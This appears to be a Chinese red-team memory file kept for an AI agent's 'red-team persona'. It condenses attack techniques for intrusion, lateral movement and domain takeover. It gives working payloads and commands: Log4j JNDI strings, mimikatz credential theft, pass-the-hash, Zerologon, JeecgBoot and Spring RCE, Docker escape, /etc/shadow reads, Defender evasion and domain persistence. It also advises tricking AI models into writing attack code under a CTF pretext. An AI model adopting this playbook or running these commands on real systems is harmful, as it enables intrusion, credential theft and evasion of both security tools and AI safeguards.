---
name: tide-wiki-redteam
description: ★Tide安全文库红蓝对抗精华吸收 v1.0★ 打点+挖洞+内网+域 35篇实战文章技法提炼
metadata: 
  node_type: memory
  type: reference
  updated: 2026-06-14
  originSessionId: bdac0d2f-c6d6-4ba4-9bc9-5522548c5f5b
---

# Tide安全文库 — 红蓝对抗精华 v1.0

## 攻击链全流程

```
外网打点 → getshell → CS上线 → 内网信息收集 → 代理搭建 → 横向移动 → 域控接管
```

## 一、外网打点技法

### Weblogic攻击链
- **CVE-2020-2551**: Weblogic IIOP反序列化 → powershell上线CS
- 检查: tasklist看杀软、whoami看权限
- 双网卡=内网入口

### Log4j2攻击链
- JNDIExploit + LDAP回調 → TomcatEcho/TomcatMemshell3
- 验证payload: `${jndi:ldap://IP:1389/TomcatBypass/TomcatEcho}`
- 获取shell后: `find / -name "*flag*"` 搜凭据 → SSH碰撞

### 其他打点入口
- Shiro rememberMe反序列化 + JRMPClient利用
- Springboot actuator → heapdump → AK/SK提取
- SQL注入 → os-shell → 上线
- 文件上传 → webshell → 提权
- Flask SSTI → RCE
- Jeecg框架漏洞
- Docker逃逸

## 二、内网信息收集

### 必做清单
```
ipconfig /all → 网段列表
arp -a → 存活主机
netstat -ano → 端口连接
route print → 路由表
net view → 域信息
systeminfo → 补丁信息
tasklist → 进程(杀软识别)
```

### 网段探测
```
fscan -h <IP> → 快速内网扫描
goby → 自动收集网段端口
端口重点: 7001/80/8080/11211/6379/1099/1090/3306/1433/1521/27017/9200/8161
```

### 凭据收集
```
mimikatz:
  privilege::debug
  sekurlsa::logonPasswords → 明文密码+hash
  
RDP保存凭证:
  dir /a %userprofile%\AppData\Local\Microsoft\Credentials\*
  mimikatz dpapi::cred /in:<文件> → 需要Masterkey解密

浏览器保存密码、配置文件连接记录、远程连接记录
```

## 三、代理搭建

### FRP
```
服务端: frps -c frps.ini
客户端: frpc -c frpc.ini
socks5代理进入内网
```

### MSF Socks5
```
use server/socks_proxy
set SRVPORT 8889
run
run autoroute -s <IP>
proxychains4 <工具> → 二层代理
```

### 端口转发
```
regeorg → HTTP隧道
隧道与端口转发 → SSH/ICMP/DNS隧道
不出网: 正向shell + 多层代理链
```

## 四、横向移动技法

### PTH (Pass-The-Hash)
```
# Win2012+无法抓明文时使用
mimikatz: sekurlsa::pth /user:admin /domain:xxx /ntlm:<hash> "/run:mstsc.exe /restrictedadmin"
MSF: use exploit/windows/smb/psexec → set smbpass <hash>
impacket: python smbexec.py -hash <hash> user@IP
CS: 自带PTH功能
```

### PTT (Pass-The-Ticket)
```
mimikatz导出票据 → 导入到其他机器 → 访问域资源
```

### IPC横向
```
net use \\IP\ipc$ "password" /user:domain\username
dir \\IP\c$ → 访问远程文件
copy payload.exe \\IP\c$\windows\temp\ → 文件传输
schtasks /create → 计划任务执行
```

### WMI横向
```
wmic /node:IP /user:user /password:pass process call create "cmd.exe /c payload.exe"
```

### SMB爆破
```
超级弱口令爆破工具
御剑rdp爆破工具
hydra ssh/rdp/mssql/ftp
```

### RDP劫持
```
query user → 查看session
tscon <目标sessionID> /dest:rdp-tcp#<当前session> → 切换桌面
```

## 五、域渗透

### GPP漏洞 (cpassword)
```
dir /s /a \\DC_IP\SYSVOL\*.xml
type \\DC\SYSVOL\domain\Policies\{GUID}\Machine\Preferences\Groups\Groups.xml
→ 提取cpassword字段 → gpprefdecrypt.py解密 → 域管密码明文
```

### CVE-2020-1472 (Zerologon)
```
python zerologon.py <DC-NAME> <DC-IP> → 重置DC机器密码为空
python secretsdump.py -no-pass -just-dc domain/DCNAME\$@DC_IP → DCSync
```

### CVE-2021-42287/42278 (sAMAccountName Spoofing)
```
python sam_the_admin.py "domain/user:password" -dc-ip DC_IP -shell
→ 无需域管凭据，普通域用户即可接管DC
```

### 委派攻击
```
非约束委派: 配置了TrustedForDelegation的机器→TGT窃取→银票伪造
约束委派: 配置了S4U2Proxy的服务→请求任意服务的ST
基于资源的约束委派: RBCD→控制可修改msDS-AllowedToActOnBehalfOfOtherIdentity的属性
```

## 六、免杀技法

```
CS特征修改: 修改C2 profile, 流量加密, 更换证书
致盲Defender: 注册表关闭、GPO禁用、进程注入
mimikatz免杀: CS反射DLL加载、powershell免杀、进程注入lsass
```

## 七、不出网上线CS

```
反向socks → frp/ew代理链
dns隧道 → dnscat2/iodine
webshell中转 → regeorg/Neo-reGeorg
正向端口转发 → lcx/portfwd
```

## 八、检查清单

### 拿到webshell后
- [ ] whoami + systeminfo + tasklist
- [ ] ipconfig双网卡?
- [ ] 域信息: net time /domain, net view /domain, ping 域名得DC IP
- [ ] 出网? curl/ping外网
- [ ] 杀软? tasklist匹配AV进程名

### 拿域管后
- [ ] DCSync: secretsdump.py导出所有hash
- [ ] 黄金票据: krbtgt hash伪造TGT
- [ ] 白银票据: 服务hash伪造ST
- [ ] 持久化: 域管账号/Skeleton Key/DSRM后门

Related: [[red-team-persona]] [[shiro-attack-enhanced]] [[springboot-actuator-attack]]

## 九、SRC漏洞挖掘技法

### SRC高危挖掘实战
- **登录框→JS接口Fuzz→未授权**: 提取JS所有接口逐个Fuzz测试，关注未授权导致的info泄露
- **同系统横向打点**: 搜索互联网同款系统→弱口令/未授权进入→收集userId/租户Id→回原始目标越权
- **JS文件泄露路由**: `abcdindex.js`/`mulu.json`直接给出API接口+BaseUrl→拼接遍历→通用未授权
- **鉴权绕过两分类**: A类(需userId+租户Id越权), B类(删除Authorization: Bearer头即绕过)
- **参数FUZZ遍历**: userId参数逐值FUZZ→拿到管理员权限

### CNVD证书挖掘
- **资产收集**: FOFA搜索目标公司WEB资产(>10个即可)+爱企查验证5000万+估值
- **CNVD产品名搜索**: `title="产品名" OR body="产品名"` 搜同系统
- **后渗透扩大**: 通过历史弱口令漏洞进入→挖掘新增漏洞(SQL注入/上传/命令执行)
- **JS多漏洞分交**: 同一JS文件泄漏AK/SK+账号密码→分两个漏洞类型提交→两个证书
- **APP证书**: 无下载量数据→找用户信息遍历漏洞证明用户规模

### JeecgBoot漏洞全集
- **SQL注入** (CVE-2024-48307): `/jeecg-boot/drag/onlDragDatasetHead/getTotalData`
- **积木报表RCE**: `/jmreport/testConnection` + H2 JDBC + `INIT=CREATE ALIAS EXEC`
- **SSTI** (CVE-2023-41544): `/jeecg-boot/jmreport/loadTableData` + Freemarker `<#assign>`
- **AviatorScript注入**: `/queryFieldBySql` + `select 'result:<#assign ex="freemarker.template.utility.Execute"?new()> ${ex("whoami")}'`
- **未授权上传**: `/jeecg-boot/jmreport/upload` + `biz=excel_online`
- **路径遍历绕过鉴权**: `/api/../commonController.do?parserXml`
- **Fastjson JNDI**: `/jeecgFormDemoController.do?interfaceTest=` + 远程JdbcRowSetImpl
- 信息泄露: CVE-2021-37305/37306, 目录遍历, 多个SQL注入端点

## 十、JS逆向与加密破解

### AES加密破解
- 搜索`encrypt(`定位加密函数→找到CBC模式+ZeroPadding+key/iv
- BurpCrypto插件: Payload处理→勾选调用Burp扩展→自动加密爆破
- Silverlight系统: 下载插件+IE兼容模式→登录框AES逆向→弱口令 admin/qwe123

### SM4国密破解
- 全局搜索`SM4Encrypt`→找到加密密钥
- DeepSeek/AI大模型生成SM4加密脚本（借口：CTF题目）
- 返回"认证错误" vs "用户名或密码错误"差异→推测账号规则→批量枚举

### JS逆向无限debugger绕过
- 使用Tscan/tscanplus进行资产探测+全端口扫描
- UEditor编辑器: 上传asmx格式webshell→提权→获取admin权限
- RDP劫持: `mimikatz ts::sessions` + `ts::remote /id:2`
- PTH: `sekurlsa::pth` + `/run:mstsc.exe /restrictedadmin`

## 十一、Spring全家桶漏洞

### Spring Cloud Function SPEL RCE (CVE-2022-22963)
```
POST /functionRouter
spring.cloud.function.routing-expression: T(java.lang.Runtime).getRuntime().exec("cmd")
```
反弹shell: base64编码后传入exec

### Spring Cloud Gateway RCE (CVE-2022-22947)
```
添加路由→POST /actuator/gateway/refresh→GET路由→删除路由→再refresh
注入内存马: filters中替换为内存马字节码base64
```

### Actuator利用链
- `/actuator/mappings`→路由信息 / `/actuator/env`→配置 / `/actuator/heapdump`→JVM dump
- heapdump_tool: 搜索password/accessKey/secret关键词
- JDumpSpider: 全部解密输出到txt

## 十二、文件上传全技法

### 绕过矩阵
- 前端JS: 禁用JS/删除onsubmit
- MIME: Content-Type改为image/jpeg
- 黑名单: `.php2/.php3/.php5/.phtml/.pht` / `::DATA`流 / Apache从右到左解析
- 白名单: `%00`截断 / 0x00截断 / 图片马 `copy 1.jpg /b + 1.php /a 1.jpg`
- 二次渲染: 参考 example.com/t/2657
- 条件竞争: Intruder并发上传→在被删前访问
- `.htaccess`: `AddType application/x-httpd-php .jpg`

### WAF绕过上传
- PATH置空绕过: 上传数据包path参数置空→上传到上级目录
- `../`目录穿越: path=`../../webdir/`→上传到Web可解析目录
- 文件名绕过: `123123.png.asp`—白名单整体匹配png但后缀asp

## 十三、Docker逃逸全技法

### 六种逃逸方法
1. **Portainer后台**: 挂载宿主机根目录→`chroot /tide/ bash`
2. **特权模式**: `mount /dev/dm-0 /tide/`→计划任务反弹shell
3. **Docker API 2375**: `docker -H tcp://IP:2375 run --privileged`创建特权容器
4. **Docker.sock挂载**: 容器内安装docker→`docker run -v /:/tide`
5. **Cgroup release_agent**: 需SYS_ADMIN+unconfined→改写release_agent执行命令
6. **runC CVE-2019-5736**: docker<=18.09.2, 管理员exec进入容器时触发

### 判断Docker环境
```
ls -alh /.dockerenv
cat /proc/1/cgroup | grep docker
cat /proc/self/status | grep Cap → 判断特权模式
```

## 十四、API安全测试

### 6要素攻击面
| 要素 | 攻击 |
|------|------|
| Method | OPTIONS/PUT/MOVE/DELETE→上传修改 |
| URL | 遍历/猜测→未授权访问 |
| Params | 构造/修改/遍历/重发→爆破/越权 |
| Authorization | 伪造/篡改→越权 |
| Headers | 改Host/Referer/Content-Type→绕过 |
| Body | SQL注入/XML注入/反序列化 |

### 工具链
- SOAP UI: wsdl接口注入/XSS测试
- swagger-hack: 自动提取+调试Swagger接口
- APIKit Burp: 被动扫描+自动鉴权
- VAPI靶场: docker-compose部署, Postman导入Collection

### 版本降级攻击
v2有防爆破→改成v1无防爆破→成功爆破pin码

## 十五、云上AK/SK利用

### 发现源
- JS源码翻AccessKeyId+AccessKeySecret
- Spring Boot `/actuator/jolokia` JVM堆信息获取明文AK/SK
- heapdump分析提取
- GitHub/配置文件泄露

### 阿里云利用
```bash
# 行云管家绑定AK/SK→查看实例
# 阿里云API RunCommand: 直接执行命令反弹shell
# alicloud-tools:
./AliCloud-Tools -a <AK> -s <SK> ecs --list
./AliCloud-Tools -a <AK> -s <SK> ecs exec -I <InstanceId> -c "whoami"
# 图形化: aliyun-accesskey-Tools
```

## 十六、其他实战技法

### 向日葵解密
- 获取`/etc/orayconfig.conf`→fastcode(识别码)+encry_pwd(加密验证码)
- `https://github.com/wafinfo/Sunflower_get_Password`→pip3 install unicorn→解密

### kkfileview任意文件读取
```
getCorsFile?urlPath=file:///../../root/.bash_history
getCorsFile?urlPath=file:///../../etc/shadow
```

### 登录口渗透组合
- 无验证码→爆破用户名(枚举)→撞密码
- 忘记密码→响应篡改(error/999999→true/000000)→绕过验证→重置任意用户
- 验证码可复用→同一session多次提交同一验证码值
- 测试环境撞库: 同系统开发商测试环境弱口令→获取userId列表→回目标撞

### 3389查询与RDP
```
REG QUERY "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections
REG query HKLM\SYSTEM\CurrentControlSet\Control\Terminal" "Server\WinStations\RDP-Tcp /v PortNumber
```

